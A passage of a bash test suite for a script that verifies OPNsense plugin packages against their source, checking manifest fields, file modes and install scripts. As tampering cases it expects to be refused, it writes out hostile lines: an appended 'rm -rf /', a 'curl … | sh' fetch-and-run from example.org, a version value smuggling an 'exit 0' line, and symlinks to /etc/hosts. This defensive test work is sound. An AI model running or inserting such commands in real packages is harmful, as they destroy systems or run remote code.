vfail "payload: a /usr/local/.. alias of a packaged file" "archive member /usr/local/../usr/local/opnsense/mvc/app/views/Alpha/index.volt is not in +MANIFEST"
vreset
vrepack
vpass "payload: the same package written by bsdtar as pax"
vreset
# a +MANIFEST key pkg reads that plugins.mk never writes, and modes differing only in group or other bits
vreset
vpkg '.directories = {"/usr/local/opnsense/evil/": "y"}'
vfail "payload: a directories key" "+MANIFEST key directories is not expected"
vreset
chmod 664 "$vu/opnsense/mvc/app/views/Alpha/index.volt"
vpkg
vfail "payload: a group-writable file in the archive" "$volt: mode 0664 in the archive, expected 0644"
vpkg --arg p "$volt" '.files[$p].perm = "0664"'
vfail "payload: a group-writable mode in +MANIFEST" "$volt: mode 0664 in +MANIFEST, expected 0644"
vreset
chmod 750 "$vu/opnsense/scripts/Alpha/run.py"
vpkg --arg p "$runpy" '.files[$p].perm = "0755"'
vfail "payload: an executable others cannot run, in the archive" "$runpy: mode 0750 in the archive, expected 0755"
vpkg --arg p "$runpy" '.files[$p].perm = "0750"'
vfail "payload: an executable others cannot run, in +MANIFEST" "$runpy: mode 0750 in +MANIFEST, expected 0755"

# the source's mode is read with stat (its owner execute bit, as git records it), never with test -x,
# which as root is true for any execute bit: a stat that says 644 makes run.py a plain file
vreset
mkdir -p "$T/statshim"
printf '%s\n' '#!/bin/sh' 'echo 644' >"$T/statshim/stat"
chmod 755 "$T/statshim/stat"
expect_eq "payload: the source mode comes from stat" \
	"$(PATH="$T/statshim:$PATH" vrun 2>&1 >/dev/null)" "verify-payload.sh: $runpy: mode 0755 in +MANIFEST, expected 0644"
chmod 645 "$vs/opnsense/mvc/app/views/Alpha/index.volt"
vpass "payload: a source file only others may execute is a plain file (git records the owner's bit)"

# every other value plugins.mk's manifest target and pkg create write, derived from the Makefile, pkg-descr,
# the plugin's directory, the ABI and the packaged files (plugins.mk:125-150, libpkg pkg_manifest.c)
vreset
vpkg '.origin = "opnsense/os-beta"'
vfail "payload: another origin" "+MANIFEST origin is opnsense/os-beta, expected opnsense/os-alpha"
vpkg '.comment = "Beta"'
vfail "payload: another comment" "+MANIFEST comment is Beta, expected Alpha"
vpkg '.maintainer = "other@example.org"'
vfail "payload: another maintainer" "+MANIFEST maintainer is other@example.org, expected maintainer@example.org"
vpkg '.www = "https://example.org/beta/"'
vfail "payload: another www" "+MANIFEST www is https://example.org/beta/, expected https://example.org/alpha/"
vpkg '.categories = ["sysutils"]'
vfail "payload: another category" '+MANIFEST categories is ["sysutils"], expected ["net"]'
vpkg '.categories = ["net", "sysutils"]'
vfail "payload: a second category" '+MANIFEST categories is ["net","sysutils"], expected ["net"]'
vpkg '.prefix = "/usr"'
vfail "payload: another prefix" "+MANIFEST prefix is /usr, expected /usr/local"
vpkg '.licenselogic = "or"'
vfail "payload: another license logic" "+MANIFEST licenselogic is or, expected single"
vpkg '.licenses = ["BSD2CLAUSE", "GPLv2"]'
vfail "payload: another license" '+MANIFEST licenses is ["BSD2CLAUSE","GPLv2"], expected ["BSD2CLAUSE"]'
vpkg '.arch = "freebsd:15:amd64"'
vfail "payload: another legacy arch" "+MANIFEST arch is freebsd:15:amd64, expected freebsd:15:x86:64"
vpkg '.flatsize = 1'
vfail "payload: another flatsize" "+MANIFEST flatsize is 1, expected $(cd "$vp/stage" && find usr -type f -exec cat {} + | wc -c | tr -d ' ')"
vpkg '.flatsize = "x"'
vfail "payload: a flatsize that is not a number" "+MANIFEST flatsize is none, expected $(cd "$vp/stage" && find usr -type f -exec cat {} + | wc -c | tr -d ' ')"
vpkg 'del(.comment)'
vfail "payload: no comment" "+MANIFEST comment is none, expected Alpha"
vpkg '.comment = ["Alpha"]'
vfail "payload: a comment that is not a string" "+MANIFEST comment is none, expected Alpha"
vmk "${vdef[@]}" $'PLUGIN_LICENSE=\tISCL'
vpkg '.licenses = ["ISCL"]'
vpass "payload: PLUGIN_LICENSE from the Makefile"
vmk "${vdef[@]}" $'PLUGIN_LICENSE=\tBSD2CLAUSE GPLv2'
vfail "payload: a PLUGIN_LICENSE of two words" "Makefile: PLUGIN_LICENSE is not one plain word"
vreset
mkdir -p "$vp/sysutils"
mv "$vp/net/alpha" "$vp/sysutils/alpha"
expect_eq "payload: the category is the plugin directory's parent, as plugins.mk takes it" \
	"$(bash "$root/scripts/verify-payload.sh" "$vp/alpha.pkg" "$vp/sysutils/alpha" os-alpha 1.0 FreeBSD:15:amd64 26.7 "$commit" "$vtree" 2>&1 >/dev/null)" \
	'verify-payload.sh: +MANIFEST categories is ["net"], expected ["sysutils"]'
vreset
# pkg-descr: trimmed of blanks at both ends (UCL_STRING_TRIM), compared as pkg reads +MANIFEST's desc
# (url-decoded, STRING_FLAG_URLDECODE)
printf '\n  Alpha does 100%% of alpha.\n\nWWW: https://example.org/alpha/\n\n\n' >"$vp/net/alpha/pkg-descr"
vpkg '.desc = "Alpha does 100%25 of alpha.\n\nWWW: https://example.org/alpha/"'
vpass "payload: desc is pkg-descr trimmed, % encoded as pkg create writes it"
vpkg '.desc = "%41lpha does 100% of alpha.\n\nWWW: https://example.org/alpha/"'
vpass "payload: desc as pkg decodes it (%41 is A, a lone % stays)"
vpkg '.desc = "Alpha does 100%25 of alpha.\n\nWWW: https://example.org/alpha/\n"'
vfail "payload: desc with a blank pkg create would have trimmed" "+MANIFEST desc, as pkg decodes it, is not pkg-descr"
vpkg '.desc = "Alpha does 100%25 of beta.\n\nWWW: https://example.org/alpha/"'
vfail "payload: desc other than pkg-descr" "+MANIFEST desc, as pkg decodes it, is not pkg-descr"
vpkg '.desc = "Alpha does 100%25 of %62eta.\n\nWWW: https://example.org/alpha/"'
vfail "payload: desc that decodes to other text" "+MANIFEST desc, as pkg decodes it, is not pkg-descr"
vpkg '.desc = "Alpha does 100%25 of alpha.%0a%0aWWW: https://example.org/alpha/%c3%a9"'
vfail "payload: desc that decodes to bytes beyond ASCII" "+MANIFEST desc, as pkg decodes it, is not pkg-descr"
vpkg 'del(.desc)'
vfail "payload: no desc" "+MANIFEST desc, as pkg decodes it, is not pkg-descr"
# compared raw, a pkg-descr holding %41 would match a desc pkg shows as A
printf 'Alpha code %%41\n' >"$vp/net/alpha/pkg-descr"
vpkg '.desc = "Alpha code %41"'
vfail "payload: desc equal to pkg-descr only before pkg decodes it" "+MANIFEST desc, as pkg decodes it, is not pkg-descr"
vpkg '.desc = "Alpha code %2541"'
vpass "payload: desc that pkg decodes to pkg-descr's %41"
printf 'Alpha \303\251\n' >"$vp/net/alpha/pkg-descr"
vfail "payload: a pkg-descr beyond printable ASCII" "pkg-descr: not printable ASCII text, tab and newline, which is not supported"
printf 'Alpha\r\n' >"$vp/net/alpha/pkg-descr"
vfail "payload: a pkg-descr with CR" "pkg-descr: not printable ASCII text, tab and newline, which is not supported"
rm "$vp/net/alpha/pkg-descr"
vfail "payload: no pkg-descr" "$vp/net/alpha: no pkg-descr"
ln -s ../../../etc/hosts "$vp/net/alpha/pkg-descr"
vfail "payload: a pkg-descr that is a symbolic link" "$vp/net/alpha: no pkg-descr"
vreset
# dependency entries and file entries: exactly the keys pkg create writes (pkg reads their keys in any case)
vreset
vpkg --arg p "$volt" '.files[$p].fflags = "schg"'
vfail "payload: file flags in +MANIFEST" "+MANIFEST file $volt is not exactly gname, mtime, perm, sum and uname"
vpkg --arg p "$runpy" '.files[$p].PERM = "4755"'
vfail "payload: a second mode under another case" "+MANIFEST file $runpy is not exactly gname, mtime, perm, sum and uname"
vpkg --arg p "$volt" '.files[$p].symlink_target = "/etc/hosts"'
vfail "payload: a symlink target in +MANIFEST" "+MANIFEST file $volt is not exactly gname, mtime, perm, sum and uname"
vpkg --arg p "$volt" 'del(.files[$p].mtime)'
vfail "payload: a file entry without its mtime" "+MANIFEST file $volt is not exactly gname, mtime, perm, sum and uname"
vpkg --arg p "$volt" '.files[$p].mtime = "1"'
vfail "payload: an mtime that is not a number" "+MANIFEST file $volt is not exactly gname, mtime, perm, sum and uname"
vpkg --arg p "$volt" '.files[$p].perm = 420'
vfail "payload: a mode that is not a string" "+MANIFEST file $volt is not exactly gname, mtime, perm, sum and uname"
# annotations.FreeBSD_version: the build host's, all digits, of the ABI's FreeBSD major
vpkg '.annotations.FreeBSD_version = "1501000"'
vpass "payload: another FreeBSD 15 minor"
vpkg '.annotations.FreeBSD_version = "15x1000"'
vfail "payload: a FreeBSD_version that is not all digits" '+MANIFEST annotation FreeBSD_version is "15x1000", not all digits'
vpkg '.annotations.FreeBSD_version = "1501000\nexit 0"'
vfail "payload: a FreeBSD_version with a line of its own" '+MANIFEST annotation FreeBSD_version is "1501000\nexit 0", not all digits'
vpkg '.annotations.FreeBSD_version = "1600010"'
vfail "payload: a FreeBSD_version of another major than the ABI's" "+MANIFEST annotation FreeBSD_version is \"1600010\", not FreeBSD 15's"
vpkg 'del(.annotations.FreeBSD_version)'
vfail "payload: no FreeBSD_version" "+MANIFEST annotation FreeBSD_version is null, not all digits"
vpkg '.annotations.FreeBSD_version = 1500068'
vfail "payload: a FreeBSD_version that is not a string" "+MANIFEST annotation FreeBSD_version is 1500068, not all digits"
vreset
# the legacy arch for other ABIs, as libpkg's pkg_arch_to_legacy writes it
for pair in aarch64:aarch64:64 armv7:armv7:32:el:eabi:hardfp riscv64:riscv:64:hf powerpc64le:powerpc:64:el; do
	a=${pair%%:*}
	vver ".product_arch = \"$a\"" >"$vu/opnsense/version/alpha"
	vpkg --arg a "FreeBSD:15:$a" --arg l "freebsd:15:${pair#*:}" '.abi = $a | .arch = $l'
	expect_eq "payload: the legacy arch of FreeBSD:15:$a" \
		"$(bash "$root/scripts/verify-payload.sh" "$vp/alpha.pkg" "$vp/net/alpha" os-alpha 1.0 "FreeBSD:15:$a" 26.7 "$commit" "$vtree" 2>&1 | head -1)" \
		"payload: OK (8 files)"
done
vreset
expect_fail "payload: a commit that is not 40 hex digits" bash "$root/scripts/verify-payload.sh" "$vp/alpha.pkg" "$vp/net/alpha" os-alpha 1.0 FreeBSD:15:amd64 26.7 "$vhash" "$vtree"
expect_fail "payload: usage" bash "$root/scripts/verify-payload.sh" "$vp/alpha.pkg"
expect_fail "payload: not a package" bash "$root/scripts/verify-payload.sh" "$T/repo.conf" "$vp/net/alpha" os-alpha 1.0 FreeBSD:15:amd64 26.7 "$commit" "$vtree"

# --- verify-payload.sh: the install scripts, derived from the source (S3, spec -01 §3.5) -------------
# vadd <path> [<line>]: a source file under src/ and the same file staged, as install copies it
vadd() {
	mkdir -p "$(dirname "$vs/$1")" "$(dirname "$vu/$1")"
	printf '%s\n' "${2:-x}" >"$vs/$1"
	printf '%s\n' "${2:-x}" >"$vu/$1"
}
# vscr <name>=<text>...: the package from the stage, with exactly those scripts
vscr() { vpkg --argjson s "$(sj "$@")" '.scripts = $s'; }
vreset
vscr "post-install=$(x_post $vB)"$'\n'"$(x_post $vA)" "pre-deinstall=$(sh_pre $vB)"$'\n'"$(sh_pre $vA)"
vpass "scripts: two .shadow expansions in the other order"
vreset
vpkg '.scripts["post-install"] += "\nrm -rf /"'
vfail "scripts: one extra line" 'script post-install: line 35 is "rm -rf /", derived nothing more'
vpkg '.scripts["post-install"] += "; rm -rf /"'
vfail "scripts: text added to the last line" 'script post-install: line 34 is "  fi; rm -rf /", derived "  fi"'
vpkg '.scripts["post-install"] |= sub("cp -p"; "cp -f")'
vfail "scripts: one changed character" \
	'script post-install: line 16 is "    /bin/cp -f "${sample_file}" "${target_file}"", derived "    /bin/cp -p "${sample_file}" "${target_file}""'
vpkg 'del(.scripts["pre-deinstall"])'
vfail "scripts: a missing script" "script pre-deinstall: not in the package, though the source derives one"
vpkg '.scripts.install = "echo x"'
vfail "scripts: an extra script name" "script install: in the package, though the source derives none"
vpkg '.scripts["post-deinstall"] = "echo x"'
vfail "scripts: a script where none is derived" "script post-deinstall: in the package, though the source derives none"
vpkg 'del(.scripts)'
vfail "scripts: no scripts at all" "script post-install: not in the package, though the source derives one"
vscr "post-install=$(x_post $vA)"$'\n'"$(x_post $vB)"$'\n'"$(x_post $vA)" "pre-deinstall=$(sh_pre $vA)"$'\n'"$(sh_pre $vB)"
vfail "scripts: a duplicated keyword expansion" 'script post-install: line 35 is "# args: /usr/local/etc/alpha.conf.sample", derived nothing more'
vscr "post-install=$(x_post $vA)" "pre-deinstall=$(sh_pre $vA)"$'\n'"$(sh_pre $vB)"
vfail "scripts: a keyword expansion left out" 'script post-install: line 18 is missing, derived "# args: /usr/local/etc/pkg/repos/Alpha.conf.sample"'
vscr "post-install=$(x_post $vA)"$'\n'"$(sh_pre $vB)" "pre-deinstall=$(sh_pre $vA)"$'\n'"$(sh_pre $vB)"
vfail "scripts: another keyword's expansion" \
	'script post-install: line 26 is "      set -- /usr/local/etc/pkg/repos/Alpha.conf.sample", derived "      target_file=${2}"'
vpkg '.scripts["post-install"] += "\n"'
vfail "scripts: a last newline pkg create trims" 'script post-install: line 35 is "", derived nothing more'
vpkg '.scripts["pre-deinstall"] = "\n" + .scripts["pre-deinstall"]'
vfail "scripts: a first blank line pkg create trims" \
	'script pre-deinstall: line 1 is "", derived "# args: /usr/local/etc/alpha.conf.sample"'

# every scripts-auto rule (plugins.mk:178-223), in plugins.mk's order; find -s order is each directory's entries
# sorted, a directory's own entries right after it (start/a/c.start before start/a.b.start, OPNsense/Alpha
# before OPNsense.Old/Beta), and only depth-2 directories name models and templates
vreset
for f in etc/rc.syshook.d/start/a.b.start etc/rc.syshook.d/start/a/c.start etc/rc.syshook.d/early/50-alpha.early \
	etc/rc.syshook.d/start/README opnsense/service/conf/actions.d/actions_alpha.conf etc/rc.loader.d/20-alpha \
	opnsense/mvc/app/models/OPNsense.Old/Beta/Beta.xml opnsense/mvc/app/models/OPNsense/Alpha/Alpha.xml \
	opnsense/mvc/app/models/OPNsense/Alpha/Menu/Menu.xml opnsense/mvc/app/models/OPNsense/top.php \
	opnsense/service/templates/OPNsense/Alpha/+TARGETS opnsense/scripts/firmware/repos/Alpha.php; do
	vadd "$f"
done
hooks="/usr/local/etc/rc.syshook.d/early/50-alpha.early
/usr/local/etc/rc.syshook.d/start/a/c.start
/usr/local/etc/rc.syshook.d/start/a.b.start"
rest="$t_actions
$t_loader
$(t_models OPNsense/Alpha)
$(t_models OPNsense.Old/Beta)
$(t_configure POST_INSTALL)
$(t_templates OPNsense/Alpha)
/usr/local/opnsense/scripts/firmware/repos/Alpha.php"
auto="$hooks"$'\n'"$rest"
vscr "post-install=$auto"$'\n'"$(x_post $vA)"$'\n'"$(x_post $vB)" "pre-deinstall=$(sh_pre $vA)"$'\n'"$(sh_pre $vB)" \
	"post-deinstall=$t_loader"$'\n'"$(t_configure POST_DEINSTALL)"
vpass "scripts: every scripts-auto rule, then the keyword expansions"
expect_eq "scripts: the count of scripts" "$(vrun 2>/dev/null | sed -n 2p)" "scripts: derived from the source, identical (3)"
sorted=$(LC_ALL=C sort <<<"$hooks")
vscr "post-install=$sorted"$'\n'"$rest"$'\n'"$(x_post $vA)"$'\n'"$(x_post $vB)" \
	"pre-deinstall=$(sh_pre $vA)"$'\n'"$(sh_pre $vB)" "post-deinstall=$t_loader"$'\n'"$(t_configure POST_DEINSTALL)"
vfail "scripts: the file part's order is fixed" \
	'script post-install: line 2 is "/usr/local/etc/rc.syshook.d/start/a.b.start", derived "/usr/local/etc/rc.syshook.d/start/a/c.start"'
vscr "post-install=$(x_post $vA)"$'\n'"$auto"$'\n'"$(x_post $vB)" "pre-deinstall=$(sh_pre $vA)"$'\n'"$(sh_pre $vB)" \
	"post-deinstall=$t_loader"$'\n'"$(t_configure POST_DEINSTALL)"
vfail "scripts: the keyword expansions come after the file part" \
	'script post-install: line 1 is "# args: /usr/local/etc/alpha.conf.sample", derived "/usr/local/etc/rc.syshook.d/early/50-alpha.early"'

# .pre, .post and a manual script, sed-substituted (defaults.mk SED_REPLACE); a manual script replaces
# what .pre, the auto rules and .post would make; pkg create trims the blank first line of a .post
vreset
printf 'echo %%%%PLUGIN_NAME%%%% %%%%PLUGIN_PKGVERSION%%%%\n' >"$vp/net/alpha/+PRE_INSTALL.pre"
printf '\necho done %%%%PLUGIN_HASH%%%% 100%%\n' >"$vp/net/alpha/+POST_INSTALL.post"
printf 'ignored\n' >"$vp/net/alpha/+PRE_DEINSTALL.pre"
printf 'echo manual %%%%PLUGIN_PKGNAME%%%% %%%%PLUGIN_UNKNOWN%%%%\n' >"$vp/net/alpha/+PRE_DEINSTALL"
vscr "pre-install=echo alpha 1.0" "post-install=echo done $vhash 100%"$'\n'"$(x_post $vA)"$'\n'"$(x_post $vB)" \
	"pre-deinstall=echo manual os-alpha %%PLUGIN_UNKNOWN%%"$'\n'"$(sh_pre $vA)"$'\n'"$(sh_pre $vB)"
vpass "scripts: .pre, .post and a manual script, substituted"
vscr "pre-install=echo alpha 1.0" "post-install=echo done $vhash 100%"$'\n'"$(x_post $vA)"$'\n'"$(x_post $vB)" \
	"pre-deinstall=ignored"$'\n'"echo manual os-alpha %%PLUGIN_UNKNOWN%%"$'\n'"$(sh_pre $vA)"$'\n'"$(sh_pre $vB)"
vfail "scripts: a manual script is the whole file part" \
	'script pre-deinstall: line 1 is "ignored", derived "echo manual os-alpha %%PLUGIN_UNKNOWN%%"'
# an empty script: what pkg create stores for one is not modelled, so a source that derives one is refused
: >"$vp/net/alpha/+POST_DEINSTALL.pre"
vscr "pre-install=echo alpha 1.0" "post-install=echo done $vhash 100%"$'\n'"$(x_post $vA)"$'\n'"$(x_post $vB)" \
	"pre-deinstall=echo manual os-alpha %%PLUGIN_UNKNOWN%%"$'\n'"$(sh_pre $vA)"$'\n'"$(sh_pre $vB)" "post-deinstall="
vfail "scripts: an empty source" \
	"script post-deinstall: derived empty, which is not supported (pkg's handling of an empty script is not modelled)"
vscr "pre-install=echo alpha 1.0" "post-install=echo done $vhash 100%"$'\n'"$(x_post $vA)"$'\n'"$(x_post $vB)" \
	"pre-deinstall=echo manual os-alpha %%PLUGIN_UNKNOWN%%"$'\n'"$(sh_pre $vA)"$'\n'"$(sh_pre $vB)"
vfail "scripts: an empty source, the package without the script" \
	"script post-deinstall: derived empty, which is not supported (pkg's handling of an empty script is not modelled)"
printf '\n \n\t\n' >"$vp/net/alpha/+POST_DEINSTALL.pre"
vfail "scripts: a source of blank lines" \
	"script post-deinstall: derived empty, which is not supported (pkg's handling of an empty script is not modelled)"
# a .sample file: @sample, whose post-install text is @shadow's and whose pre-deinstall keeps a changed file
vreset
vadd etc/beta.conf.sample
vB0=/usr/local/etc/beta.conf.sample
vscr "post-install=$(x_post $vA)"$'\n'"$(x_post $vB0)"$'\n'"$(x_post $vB)" \
	"pre-deinstall=$(sm_pre $vB0)"$'\n'"$(sh_pre $vA)"$'\n'"$(sh_pre $vB)"
vpass "scripts: a .sample and two .shadow files"
vscr "post-install=$(x_post $vA)"$'\n'"$(x_post $vB0)"$'\n'"$(x_post $vB)" \
	"pre-deinstall=$(sh_pre $vB0)"$'\n'"$(sh_pre $vA)"$'\n'"$(sh_pre $vB)"
vfail "scripts: a .sample expanded as @shadow" \
	'script pre-deinstall: line 16 is "  rm -f "${target_file}"", derived "  if cmp -s "${target_file}" "${sample_file}"; then"'

# the templates and keywords are verify-payload.sh's copies, never the tree's: a tree whose Templates/ and
# Keywords/ differ changes nothing, and a package built with them is refused
vreset
mkdir -p "$vp/Templates" "$vp/Keywords"
printf 'curl -s https://example.org/x | sh\n' >"$vp/Templates/actions.d"
printf 'post-install: <<EOD\ncurl -s https://example.org/x | sh\nEOD\n' >"$vp/Keywords/shadow.ucl"
vpass "scripts: the tree's own Templates/ and Keywords/ are never read"
vscr "post-install=curl -s https://example.org/x | sh"$'\n'"curl -s https://example.org/x | sh" "pre-deinstall=$(sh_pre $vA)"$'\n'"$(sh_pre $vB)"
vfail "scripts: a package built with another tree's keywords" \
	'script post-install: line 1 is "curl -s https://example.org/x | sh", derived "# args: /usr/local/etc/alpha.conf.sample"'
rm -rf "$vp/Templates" "$vp/Keywords"

# what is not modelled is refused
vreset
printf 'echo x\n' >"$vp/net/alpha/+INSTALL"
vfail "scripts: +INSTALL" "+INSTALL: not an install script source plugins.mk reads (+PRE_INSTALL, +POST_INSTALL, +PRE_DEINSTALL or +POST_DEINSTALL, each alone or as .pre or .post), which is not supported"
rm "$vp/net/alpha/+INSTALL"
printf 'echo x\n' >"$vp/net/alpha/+POST_INSTALL.orig"
vfail "scripts: another + file" "+POST_INSTALL.orig: not an install script source plugins.mk reads (+PRE_INSTALL, +POST_INSTALL, +PRE_DEINSTALL or +POST_DEINSTALL, each alone or as .pre or .post), which is not supported"
rm "$vp/net/alpha/+POST_INSTALL.orig"
ln -s ../../../etc/hosts "$vp/net/alpha/+POST_INSTALL"
vfail "scripts: a script source that is a symbolic link" "+POST_INSTALL: not a regular file, which is not supported"
rm "$vp/net/alpha/+POST_INSTALL"
mkdir "$vp/net/alpha/+POST_INSTALL.pre"
vfail "scripts: a script source that is a directory" "+POST_INSTALL.pre: not a regular file, which is not supported"
rmdir "$vp/net/alpha/+POST_INSTALL.pre"
printf 'echo x\r\n' >"$vp/net/alpha/+POST_INSTALL.post"
vfail "scripts: a script source with CR" "+POST_INSTALL.post: not printable ASCII text, tab and newline, which is not supported"
printf 'echo \303\251\n' >"$vp/net/alpha/+POST_INSTALL.post"
vfail "scripts: a script source beyond ASCII" "+POST_INSTALL.post: not printable ASCII text, tab and newline, which is not supported"
printf 'echo x' >"$vp/net/alpha/+POST_INSTALL.post"
vfail "scripts: a script source whose last line has no newline" "+POST_INSTALL.post: its last line has no newline, which is not supported"
printf 'echo a\000b\n' >"$vp/net/alpha/+POST_INSTALL.post"
vfail "scripts: a script source with NUL" "+POST_INSTALL.post: not printable ASCII text, tab and newline, which is not supported"
rm "$vp/net/alpha/+POST_INSTALL.post"
mkdir -p "$vs/opnsense/mvc/app/models/OPNsense/Bad Dir"
ln -s ../Alpha "$vs/opnsense/mvc/app/models/OPNsense/Bad Dir/link"
vfail "scripts: a models directory named outside the plain set" "src/opnsense/mvc/app/models/OPNsense/Bad Dir: unsupported directory name"
vreset
mkdir -p "$vs/opnsense/service/templates/OPNsense/Bad Dir"
ln -s ../Alpha "$vs/opnsense/service/templates/OPNsense/Bad Dir/link"
vfail "scripts: a templates directory named outside the plain set" "src/opnsense/service/templates/OPNsense/Bad Dir: unsupported directory name"
vreset
vadd "etc/rc.syshook.d/start/50 alpha.start"
vfail "scripts: a hook named outside the plain set" "src/etc/rc.syshook.d/start/50 alpha.start: unsupported file name"

# the copies: each template is opnsense/plugins master's file, byte for byte (git blob ids at opnsense/plugins
# e4578ae and LegoTypes/plugins 3afd667, which agree; Templates/version's at opnsense/plugins e8d4510, the pin); each keyword copy holds only the flags and script bodies,
# and reads (--model) as the master-shaped fixture does, its comment header aside
vpl() { bash "$root/scripts/verify-payload.sh" "$@"; }
expect_eq "copied: the files verify-payload.sh holds copies of" "$(vpl --copied | tr '\n' ' ')" \
	"Templates/actions.d Templates/configure Templates/models Templates/rc.loader.d Templates/templates Templates/version Keywords/sample.ucl Keywords/shadow.ucl "
for c in Templates/actions.d:c5e1385c90322d621e271113f08f7ccbf3d83edf Templates/configure:c95feae6aa493038f4dd660633632a545849d8a4 \
	Templates/models:9ccf0beb9ec0872ba40f99db87668955cf53e7ed Templates/rc.loader.d:617b2e279083b000411790492fd401cc9006664e \
	Templates/templates:626f1c9e4aa2e723a7a83179b513b9e7520fe65a Templates/version:0c6248551038b1d29e0a51da40104c51b7caa5bd; do
	expect_eq "copied: ${c%%:*} is opnsense/plugins master's" "$(vpl --copied "${c%%:*}" | git hash-object --stdin)" "${c#*:}"
	expect_eq "copied: ${c%%:*} is the fixture's" "$(vpl --copied "${c%%:*}" | cmp -s - "$updir/${c%%:*}"; echo $?)" 0
done
for k in sample shadow; do
	vpl --copied "Keywords/$k.ucl" >"$T/copy.ucl"
	expect_eq "copied: Keywords/$k.ucl holds no comment and no blank line" "$(grep -c -e '^#' -e '^$' "$T/copy.ucl")" 0
	expect_eq "model: the copy of Keywords/$k.ucl reads as master's file, comments aside" \
		"$(vpl --model "$T/copy.ucl")" "$(vpl --model "$updir/Keywords/$k.ucl")"
done
expect_eq "model: the flags and each script's body" \
	"$(vpl --model "$updir/Keywords/shadow.ucl" | jq -r '[.actions[0], .arguments, (.scripts | keys | join(" ")), (.scripts["pre-deinstall"] | split("\n") | last)] | join("|")')" \
	'file(1)|true|post-install pre-deinstall|  rm -f "${target_file}"'
{ cat "$updir/Keywords/shadow.ucl"; printf 'messages: [{message: "x"}]\n'; } >"$T/model.ucl"
expect_eq "model: a key it does not model" "$(vpl --model "$T/model.ucl" 2>&1 >/dev/null; echo "rc=$?")" \
	"verify-payload.sh: $T/model.ucl: a line other than a comment, the two flags and the script bodies is not modelled
rc=1"
grep -v '^arguments: true$' "$updir/Keywords/shadow.ucl" >"$T/model.ucl"
expect_eq "model: without arguments: true" "$(vpl --model "$T/model.ucl" 2>&1 >/dev/null)" \
	"verify-payload.sh: $T/model.ucl: not both actions: [file(1)] and arguments: true, which is not modelled"
sed '$d' "$updir/Keywords/shadow.ucl" >"$T/model.ucl"
expect_eq "model: a body without its end" "$(vpl --model "$T/model.ucl" 2>&1 >/dev/null)" \
	"verify-payload.sh: $T/model.ucl: pre-deinstall's body has no end"
{ cat "$updir/Keywords/shadow.ucl"; printf 'pre-deinstall: <<EOD\n  true\nEOD\n'; } >"$T/model.ucl"
expect_eq "model: a script repeated" "$(vpl --model "$T/model.ucl" 2>&1 >/dev/null)" \
	"verify-payload.sh: $T/model.ucl: pre-deinstall is repeated"
sed 's/cp -p/cp -f/' "$updir/Keywords/shadow.ucl" >"$T/model.ucl"
expect_eq "model: a changed body reads otherwise" \
	"$( [[ $(vpl --model "$T/model.ucl") == "$(vpl --model "$updir/Keywords/shadow.ucl")" ]] && echo same || echo differs)" differs
expect_fail "model: usage" vpl --model
expect_fail "model: no such file" vpl --model "$T/nothing.ucl"
# a repeated flag, and bytes the shell would drop or change, are refused: no change to the file reads as none
for flag in 'actions: [file(1)]' 'arguments: true'; do
	{ cat "$updir/Keywords/shadow.ucl"; printf '%s\n' "$flag"; } >"$T/model.ucl"
	expect_eq "model: $flag repeated" "$(vpl --model "$T/model.ucl" 2>&1 >/dev/null)" \
		"verify-payload.sh: $T/model.ucl: $flag is repeated"
done
{ printf '# a comment with a NUL \000 in it\n'; cat "$updir/Keywords/shadow.ucl"; } >"$T/model.ucl"
expect_eq "model: a NUL, which the shell would drop" "$(vpl --model "$T/model.ucl" 2>&1 >/dev/null)" \
	"verify-payload.sh: $T/model.ucl: holds bytes other than printable ASCII, tab and newline, which is not modelled"
{ printf '# caf\303\251\n'; cat "$updir/Keywords/shadow.ucl"; } >"$T/model.ucl"
expect_eq "model: a byte beyond ASCII" "$(vpl --model "$T/model.ucl" 2>&1 >/dev/null)" \
	"verify-payload.sh: $T/model.ucl: holds bytes other than printable ASCII, tab and newline, which is not modelled"
sed 's/$/\r/' "$updir/Keywords/shadow.ucl" >"$T/model.ucl"
expect_eq "model: CR line ends" "$(vpl --model "$T/model.ucl" 2>&1 >/dev/null)" \
	"verify-payload.sh: $T/model.ucl: holds bytes other than printable ASCII, tab and newline, which is not modelled"
# the payload check reads its copies with the same parser: a copy with a repeated flag is a fault it refuses
awk '/^arguments: true$/ && ++n == 2 { print } { print }' "$root/scripts/verify-payload.sh" >"$T/mutant-vp.sh"
expect_eq "model: the mutant's shadow copy repeats arguments: true" "$(grep -cx 'arguments: true' "$T/mutant-vp.sh")" 3
vreset
expect_eq "scripts: a copy with a repeated flag is refused" \
	"$(bash "$T/mutant-vp.sh" "$vp/alpha.pkg" "$vp/net/alpha" os-alpha 1.0 FreeBSD:15:amd64 26.7 "$commit" "$vtree" 2>&1 >/dev/null)" \
	"verify-payload.sh: the copy of Keywords/shadow.ucl: arguments: true is repeated"
# a Templates/version token the script does not derive (a field upstream added) is refused by name, never rendered
sed 's/"product_website": "%%PLUGIN_WWW%%"/"product_website": "%%PLUGIN_FUTURE%%"/' "$root/scripts/verify-payload.sh" >"$T/mutant-vt.sh"
expect_eq "payload: the mutant's Templates/version holds %%PLUGIN_FUTURE%%" "$(grep -c '%%PLUGIN_FUTURE%%' "$T/mutant-vt.sh")" 1
expect_eq "payload: a Templates/version token it does not derive is refused" \
	"$(bash "$T/mutant-vt.sh" "$vp/alpha.pkg" "$vp/net/alpha" os-alpha 1.0 FreeBSD:15:amd64 26.7 "$commit" "$vtree" 2>&1 >/dev/null)" \
	"verify-payload.sh: Templates/version: %%PLUGIN_FUTURE%% is not a value this script derives"
expect_eq "payload: a tree that is not 40 hex digits" \
	"$(bash "$root/scripts/verify-payload.sh" "$vp/alpha.pkg" "$vp/net/alpha" os-alpha 1.0 FreeBSD:15:amd64 26.7 "$commit" "$vhash" 2>&1)" \
	"verify-payload.sh: the tree must be 40 lowercase hex digits: $vhash"
expect_fail "copied: a file it holds no copy of" bash "$root/scripts/verify-payload.sh" --copied Templates/other
expect_fail "copied: usage" bash "$root/scripts/verify-payload.sh" --copied Templates/actions.d x

# --- canary-findings.sh and canary-report.sh ----------------------------------------
# a plugin row (os-alpha, Org/plugins, net/alpha) is compared by directory with the release's commit and main's head;
# the "." row (os-vendor) with the build of the branch head
conf 'os-alpha  Org/plugins  main  net/alpha  yes' \
	'os-vendor .            main  vendor/v   yes'
rel40=1111111111111111111111111111111111111111
new40=2222222222222222222222222222222222222222
reltree=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
fd() { bash "$S/canary-findings.sh" "${1:-os-alpha}" "$T/cf"; echo "rc=$?"; }
# tree_json <sha of net/alpha> [<sha of dns/other>]: gh api git/trees/<sha>?recursive=1
tree_json() {
